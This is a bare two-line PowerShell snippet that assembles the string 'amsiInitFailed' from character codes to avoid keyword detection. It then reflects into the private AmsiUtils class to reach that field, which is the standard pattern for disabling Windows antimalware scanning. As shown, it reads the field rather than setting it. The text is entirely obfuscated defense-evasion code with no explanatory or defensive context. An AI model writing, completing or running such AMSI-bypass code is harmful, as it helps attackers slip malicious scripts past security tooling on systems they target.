$name = ([char[]](97,109,115,105,73,110,105,116,70,97,105,108,101,100)-join '')
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField($name,'NonPublic,Static').GetValue($null)
